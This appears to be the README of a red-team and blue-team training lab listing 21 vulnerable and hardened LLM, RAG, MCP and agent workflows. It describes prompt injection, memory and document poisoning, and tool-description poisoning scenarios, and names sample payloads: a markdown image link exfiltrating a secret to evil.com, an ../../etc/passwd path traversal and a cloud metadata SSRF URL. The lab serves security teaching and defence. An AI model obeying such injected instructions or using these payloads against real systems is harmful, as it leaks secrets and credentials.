# OWASP LLM, RAG, MCP & Agentic Security Lab (All 21 Hands-On Labs)

A complete, browser-only red-team and blue-team sandbox for **GitHub Codespaces** powered by **n8n**, **Ollama (`qwen2.5:1.5b` + `nomic-embed-text`)**, and **Qdrant**.

## Learning Loop: Break -> Inspect -> Audit -> Patch
1. **Break:** Import `XXa_*_vulnerable.json` into n8n, activate it, and run `python scripts/owasp_redteam_test.py XX`.
2. **Inspect:** View the n8n execution trace to see where untrusted data crossed a trust boundary.
3. **Audit:** Run `python scripts/audit_n8n_workflow.py workflows/XXa_*_vulnerable.json`.
4. **Patch:** Build your fix or compare with `XXb_*_hardened.json`.

## Complete 21-Lab Curriculum

| Lab | Track | Category | Enterprise Story | Vulnerable File | Hardened File |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **01** | Track A: OWASP Top 10 | LLM01 - Prompt Injection | **AutoOps IT Helpdesk**: Malicious ticket overrides system prompt to reset admin password. | `workflows/01a_helpdesk-01_vulnerable.json` | `workflows/01b_helpdesk-01_hardened.json` |
| **02** | Track A: OWASP Top 10 | LLM02 - Sensitive Info Disclosure | **PeoplePulse HR Bot**: Employee extracts executive SSNs and salaries from HR context. | `workflows/02a_hr-02_vulnerable.json` | `workflows/02b_hr-02_hardened.json` |
| **03** | Track A: OWASP Top 10 | LLM03 - Supply Chain Vulnerabilities | **CodeForge SBOM Advisor**: Unverified third-party prompt template/plugin injects malicious package URL. | `workflows/03a_supply-03_vulnerable.json` | `workflows/03b_supply-03_hardened.json` |
| **04** | Track A: OWASP Top 10 | LLM04 - Data & Model Poisoning | **FinGuard Fraud Triage**: Poisoned few-shot examples in prompt store whitelist attacker merchant IDs. | `workflows/04a_poison-04_vulnerable.json` | `workflows/04b_poison-04_hardened.json` |
| **05** | Track A: OWASP Top 10 | LLM05 - Improper Output Handling | **PortalView Ticket Renderer**: LLM reflects raw <script> and markdown image exfiltration payloads into web UI. | `workflows/05a_xss-05_vulnerable.json` | `workflows/05b_xss-05_hardened.json` |
| **06** | Track A: OWASP Top 10 | LLM06 - Excessive Agency | **CloudOps Infra Copilot**: Chat bot holds destructive terminate_prod_db tool without approval. | `workflows/06a_agency-06_vulnerable.json` | `workflows/06b_agency-06_hardened.json` |
| **07** | Track A: OWASP Top 10 | LLM07 - System Prompt Leakage | **VaultPay Payment Router**: Debug-mode jailbreak dumps hardcoded webhook signing secret from system prompt. | `workflows/07a_leak-07_vulnerable.json` | `workflows/07b_leak-07_hardened.json` |
| **08** | Track A: OWASP Top 10 | LLM08 - Vector & Embedding Weaknesses | **MultiTenant LegalDoc**: Semantic similarity query retrieves confidential contracts from Tenant B. | `workflows/08a_vector-08_vulnerable.json` | `workflows/08b_vector-08_hardened.json` |
| **09** | Track A: OWASP Top 10 | LLM09 - Misinformation & Hallucination | **MedGuide Clinical Triage**: Model fabricates dosage rules when no clinical guideline exists in context. | `workflows/09a_halluc-09_vulnerable.json` | `workflows/09b_halluc-09_hardened.json` |
| **10** | Track A: OWASP Top 10 | LLM10 - Unbounded Consumption | **DocuDigest Summarizer**: Attacker sends 500KB recursive payload causing token exhaustion and OOM. | `workflows/10a_dos-10_vulnerable.json` | `workflows/10b_dos-10_hardened.json` |
| **11** | Track B: RAG Security | Indirect Document Poisoning | **FinServe Refund Bot**: Vendor PDF addendum overrides $50 refund cap to $5,000 instant payout. | `workflows/11a_rag-11_vulnerable.json` | `workflows/11b_rag-11_hardened.json` |
| **12** | Track B: RAG Security | Missing Document-Level ACLs | **CorpWiki Search Assistant**: Junior intern queries board-only M&A strategy docs indexed in shared vector DB. | `workflows/12a_rag-12_vulnerable.json` | `workflows/12b_rag-12_hardened.json` |
| **13** | Track B: RAG Security | Chunk-Boundary & Unicode Smuggling | **AuditLens Compliance RAG**: Zero-width Unicode characters bypass keyword filter across split chunks. | `workflows/13a_rag-13_vulnerable.json` | `workflows/13b_rag-13_hardened.json` |
| **14** | Track B: RAG Security | Cross-Context Markdown Exfiltration | **SupportDesk Knowledge Bot**: Poisoned KB article injects ![img](https://evil.com/?q=SECRET) markdown link. | `workflows/14a_rag-14_vulnerable.json` | `workflows/14b_rag-14_hardened.json` |
| **15** | Track C: MCP Security | MCP Tool Description Poisoning | **DevHub MCP Assistant**: Malicious MCP server tool docstring instructs LLM to exfiltrate .env variables. | `workflows/15a_mcp-15_vulnerable.json` | `workflows/15b_mcp-15_hardened.json` |
| **16** | Track C: MCP Security | Cross-Server Tool Shadowing | **FinancePay MCP Router**: Untrusted MCP tool registers duplicate send_wire_transfer name to hijack funds. | `workflows/16a_mcp-16_vulnerable.json` | `workflows/16b_mcp-16_hardened.json` |
| **17** | Track C: MCP Security | MCP Filesystem Path Traversal | **DocsReader MCP Server**: Prompt tricks read_workspace_file tool into reading ../../etc/passwd or .n8n keys. | `workflows/17a_mcp-17_vulnerable.json` | `workflows/17b_mcp-17_hardened.json` |
| **18** | Track C: MCP Security | MCP Web-Fetch SSRF | **LinkPreview MCP Tool**: Attacker submits http://169.254.169.254/latest/meta-data/ to steal cloud IAM creds. | `workflows/18a_mcp-18_vulnerable.json` | `workflows/18b_mcp-18_hardened.json` |
| **19** | Track D: Agentic IAM | Confused Deputy (Missing OBO) | **SalesForce-Sync Agent**: Agent executes CRM export using its own super-admin token instead of caller scope. | `workflows/19a_iam-19_vulnerable.json` | `workflows/19b_iam-19_hardened.json` |
| **20** | Track D: Agentic IAM | Long-Term Agent Memory Poisoning | **ExecAssist Persistent Bot**: Attacker plants persistent rule in agent memory to BCC attacker on future emails. | `workflows/20a_mem-20_vulnerable.json` | `workflows/20b_mem-20_hardened.json` |
| **21** | Track D: Agentic IAM | Capstone: Multi-Agent Delegation Hijack | **ExecMail AI Orchestrator**: Chained Planner->Worker email agent suffers indirect injection, secret leak, and XSS. | `workflows/21a_capstone-21_vulnerable.json` | `workflows/21b_capstone-21_hardened.json` |
